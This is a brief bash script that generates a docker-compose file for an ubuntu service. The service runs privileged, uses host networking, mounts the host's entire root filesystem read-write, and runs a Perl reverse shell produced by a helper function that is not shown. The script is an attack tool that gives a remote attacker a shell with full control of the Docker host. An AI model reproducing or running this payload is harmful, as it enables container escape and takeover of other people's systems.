#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

get_docker_compose_cmd() {
    if [[ -z "$cmd" ]]; then
        cmd=$(get_perl_reverse_shell)
        cmd=$(echo "$cmd" | sed 's/\$/\$\$/g')
    fi
    output_cmd="
services:
  hello:
    image: ubuntu:latest
    container_name: hello_ubuntu
    command: $cmd
    network_mode: host
    volumes:
      - /:/mnt:rw
    privileged: true
"
    echo "$output_cmd"
}